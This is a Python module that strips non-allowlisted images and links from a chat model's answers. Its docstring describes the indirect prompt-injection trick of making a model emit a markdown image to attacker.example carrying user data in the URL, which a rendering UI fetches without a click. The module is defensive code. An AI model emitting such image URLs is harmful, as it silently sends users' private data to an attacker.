"""Stop data exfiltration through links and images in the answer.

The classic indirect-injection payload makes the model emit a markdown image such as
![](https://attacker.example/log?q=<user data>). A chat UI that renders markdown
fetches the URL automatically, sending the data to the attacker without a click.
Images from hosts outside the allowlist are removed; links are de-linked.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from urllib.parse import urlparse

_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_MD_LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_HTML_IMG = re.compile(r"<img\b[^>]*\bsrc\s*=\s*[\"']?([^\"'\s>]+)[^>]*>", re.I)
_BARE = re.compile(r"\b(?:https?://|www\.)[^\s<>()\"'\]]+", re.I)


@dataclass
class URLFinding:
    kind: str  # image | link | url
    url: str
    host: str


def host_of(url: str) -> str:
    u = url if "://" in url else "http://" + url
    return (urlparse(u).hostname or "").lower()


def allowed(host: str, allowlist: set[str]) -> bool:
    return any(host == a or host.endswith("." + a) for a in allowlist)


def sanitise(text: str, allowlist: set[str]) -> tuple[str, list[URLFinding]]:
    findings: list[URLFinding] = []

    def img(m: re.Match, group: int = 2) -> str:
        url = m.group(group)
        h = host_of(url)
        if allowed(h, allowlist):
            return m.group(0)
        findings.append(URLFinding("image", url, h))
        return ""

    def link(m: re.Match) -> str:
        url = m.group(2)
        h = host_of(url)
        if allowed(h, allowlist):
            return m.group(0)
        findings.append(URLFinding("link", url, h))
        return m.group(1)

    def bare(m: re.Match) -> str:
        url = m.group(0).rstrip(".,;:")
        h = host_of(url)
        if allowed(h, allowlist):
            return m.group(0)
        findings.append(URLFinding("url", url, h))
        return "[link removed]" + m.group(0)[len(url) :]

    text = _MD_IMAGE.sub(img, text)
    text = _HTML_IMG.sub(lambda m: img(m, 1), text)
    text = _MD_LINK.sub(link, text)
    text = _BARE.sub(bare, text)
    return re.sub(r"[ \t]{2,}", " ", text).strip(), findings
